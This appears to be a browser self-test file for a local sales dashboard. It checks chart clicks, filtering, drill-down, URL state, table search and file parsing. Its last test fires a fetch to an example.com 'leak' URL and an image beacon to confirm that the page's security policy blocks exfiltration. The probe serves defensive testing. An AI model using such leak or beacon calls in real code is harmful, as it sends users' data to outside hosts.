// In-browser self-test: real clicks on real charts, drill-down, shared view, and the "data never leaves the browser" guarantee.
// Run with `npm run browser-test` (Edge/Chrome headless dumps the result written to #result).
import { parseFile } from "../src/ui/index.js";
import { toXlsx, decodeState } from "../src/core/index.js";

const results = [];
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const out = document.getElementById("result");
const publish = (extra = {}) => {
  const body = JSON.stringify({ results, ...extra });
  out.textContent = body;
  fetch("/__result", { method: "POST", body }).catch(() => {}); // the test runner listens here
};
async function test(name, fn) {
  publish({ partial: true, running: name });
  try { const detail = await fn(); results.push({ name, ok: true, detail: detail ?? "" }); }
  catch (e) { results.push({ name, ok: false, detail: String(e && e.message || e) }); }
  publish({ partial: true });
}
const assert = (cond, msg) => { if (!cond) throw new Error(msg); };
const waitFor = async (fn, what, ms = 4000) => { const t0 = performance.now(); while (performance.now() - t0 < ms) { const v = fn(); if (v) return v; await sleep(50); } throw new Error(`timeout: ${what}`); };

const frame = document.getElementById("app");
// the iframe may already have loaded before this module runs, so poll instead of waiting for the event
await waitFor(() => frame.contentDocument && frame.contentDocument.readyState === "complete" && frame.contentWindow.location.href.includes("index.html"), "demo iframe", 15000);
const win = frame.contentWindow, doc = frame.contentDocument;
const violations = [];
win.addEventListener("securitypolicyviolation", (e) => violations.push(`${e.violatedDirective} ${e.blockedURI}`));
const errors = [];
win.addEventListener("error", (e) => errors.push(`${e.message} @ ${String(e.filename).split("/").pop()}:${e.lineno}`));

await test("dashboard renders with charts", async () => {
  await waitFor(() => win.__engine && doc.querySelectorAll("canvas").length >= 4, "canvases");
  assert(doc.querySelectorAll(".kit-kpi").length === 4, "4 KPI tiles");
  return `${doc.querySelectorAll("canvas").length} charts`;
});

const engine = win.__engine;
const kpi = (label) => [...doc.querySelectorAll(".kit-kpi")].find((k) => k.textContent.includes(label)).querySelector(".kit-kpi-value").textContent;
const chartFor = (title) => { const card = [...doc.querySelectorAll(".kit-card")].find((c) => c.querySelector(".kit-card-title")?.textContent === title); return win.echarts.getInstanceByDom(card.querySelector(".kit-chart")); };

function clickAt(chart, [x, y]) {
  const canvas = chart.getDom().querySelector("canvas");
  const r = canvas.getBoundingClientRect();
  const init = { bubbles: true, cancelable: true, clientX: r.left + x, clientY: r.top + y, view: win };
  const ptr = { ...init, pointerType: "mouse", pointerId: 1, isPrimary: true, button: 0 };
  canvas.dispatchEvent(new win.PointerEvent("pointermove", ptr));
  canvas.dispatchEvent(new win.MouseEvent("mousemove", init));
  canvas.dispatchEvent(new win.PointerEvent("pointerdown", { ...ptr, buttons: 1 }));
  canvas.dispatchEvent(new win.MouseEvent("mousedown", { ...init, button: 0, buttons: 1 }));
  canvas.dispatchEvent(new win.PointerEvent("pointerup", ptr));
  canvas.dispatchEvent(new win.MouseEvent("mouseup", { ...init, button: 0 }));
  canvas.dispatchEvent(new win.MouseEvent("click", { ...init, button: 0 }));
}

await test("slicer click filters everything (cross-filter)", async () => {
  const before = kpi("Ventas");
  [...doc.querySelectorAll(".kit-side .kit-slicer-item")].find((b) => b.textContent.startsWith("Zamora")).click();
  await waitFor(() => engine.selected("branch").join() === "Zamora", "branch filter");
  await sleep(300);
  assert(kpi("Ventas") !== before, "KPI changed");
  assert(doc.querySelector(".kit-chip")?.textContent.includes("Zamora"), "chip shown");
  return `${before} -> ${kpi("Ventas")}`;
});

await test("real click on a bar selects it and updates other charts", async () => {
  engine.clearAll();
  await sleep(400);
  const chart = chartFor("Por sucursal");
  const opt = chart.getOption();
  const names = opt.yAxis[0].data;
  const idx = names.indexOf("Uruapan");
  const value = opt.series[0].data[idx].value;
  const px = chart.convertToPixel({ xAxisIndex: 0, yAxisIndex: 0 }, [value / 2, "Uruapan"]);
  clickAt(chart, px);
  await waitFor(() => engine.selected("branch").join() === "Uruapan", "click selected Uruapan");
  return "Uruapan selected by a real mouse click";
});

await test("clicking a month drills down to days, breadcrumb goes back", async () => {
  engine.clearAll();
  await sleep(400);
  const chart = chartFor("Ventas en el tiempo");
  const labels = chart.getOption().xAxis[0].data;
  const i = labels.length - 2;
  const val = chart.getOption().series[0].data[i];
  const px = chart.convertToPixel({ xAxisIndex: 0, yAxisIndex: 0 }, [labels[i], val]);
  const seen = { zr: [], ec: [] };
  chart.getZr().on("click", (e) => seen.zr.push(e.target ? e.target.type : "no-target"));
  chart.on("click", (e) => seen.ec.push(`${e.componentType}:${e.dataIndex}`));
  clickAt(chart, px);
  try {
    await waitFor(() => engine.selected("month").length === 1, "month filter");
  } catch (e) {
    throw new Error(`${e.message}; point=${JSON.stringify(px)} label=${labels[i]} errors=${errors.join(" | ") || "none"} seen=${JSON.stringify(seen)} i=${i} nlabels=${labels.length}`);
  }
  await sleep(500);
  const days = chartFor("Ventas en el tiempo").getOption().xAxis[0].data.length;
  assert(days > 3 && days <= 31, `expected daily points, got ${days}`);
  doc.querySelector(".kit-crumbs button").click(); // "Todo"
  await waitFor(() => engine.selected("month").length === 0, "drill reset");
  return `${days} daily points after drilling`;
});

await test("view is stored in the URL and restores filters", async () => {
  engine.clearAll();
  engine.setIn("category", ["Bebidas"]);
  await sleep(500);
  const st = decodeState(win.location.hash);
  assert(st && st.filters.some((f) => f.column === "category"), `hash state=${JSON.stringify(st)} snapshot=${JSON.stringify(engine.snapshot())} errors=${errors.join(" | ") || "none"} scheduled=${win.__dashboard.scheduled} filters=${engine.version}`);
  return win.location.hash.slice(0, 24) + "…";
});

await test("table tab: search and pagination", async () => {
  engine.clearAll();
  [...doc.querySelectorAll(".kit-tab")].find((t) => t.textContent === "Detalle").click();
  await waitFor(() => doc.querySelectorAll(".kit-table tbody tr").length === 20, "20 rows");
  const input = doc.querySelector(".kit-table-tools input");
  input.value = "arroz"; input.dispatchEvent(new win.Event("input", { bubbles: true }));
  await sleep(300);
  const info = doc.querySelector(".kit-pager span").textContent;
  assert(/de [\d,]+$/.test(info) && !info.includes("8,657"), `search narrowed rows: ${info}`);
  return info;
});

await test("worker parses an Excel file off the main thread", async () => {
  const columns = [{ key: "a", label: "a" }, { key: "b", label: "b" }];
  const bytes = toXlsx({ XLSX: window.XLSX, columns, rows: [{ a: "x", b: 1 }, { a: "y", b: 2 }] });
  const parsed = await parseFile(new File([bytes], "prueba.xlsx"), { vendorBase: "../vendor/" });
  assert(parsed.tables[0].rows.length === 2, "2 rows");
  return "2 rows read in a worker";
});

await test("bad files show a clear Spanish message", async () => {
  let msg = "";
  try { await parseFile(new File([new Uint8Array([1, 2, 3])], "foto.png")); } catch (e) { msg = e.message; }
  assert(/no es compatible/.test(msg), msg || "no error thrown");
  return msg;
});

await test("nothing leaves the browser: no third-party requests, and probes are blocked", async () => {
  // 1) everything the dashboard itself requested so far must be same-origin
  const external = win.performance.getEntriesByType("resource").map((e) => new URL(e.name).origin).filter((o) => o !== win.location.origin);
  assert(external.length === 0, `third-party requests made by the app: ${external.join(", ")}`);
  // 2) even if some code tried to send data out, the browser must refuse
  let fetchBlocked = false, imgBlocked = false;
  try { await win.fetch("https://example.com/leak?data=1"); } catch { fetchBlocked = true; }
  await new Promise((resolve) => { const i = new win.Image(); i.onerror = () => { imgBlocked = true; resolve(); }; i.onload = resolve; i.src = "https://example.com/beacon.png"; setTimeout(resolve, 2000); });
  assert(fetchBlocked, "fetch to a third-party site was NOT blocked");
  assert(imgBlocked, "image beacon to a third-party site was NOT blocked");
  assert(violations.length >= 2, `expected CSP violation reports, got ${violations.length}`);
  return `blocked: ${violations.slice(0, 2).join(" | ")}`;
});

document.title = "DONE";
publish({ partial: false });
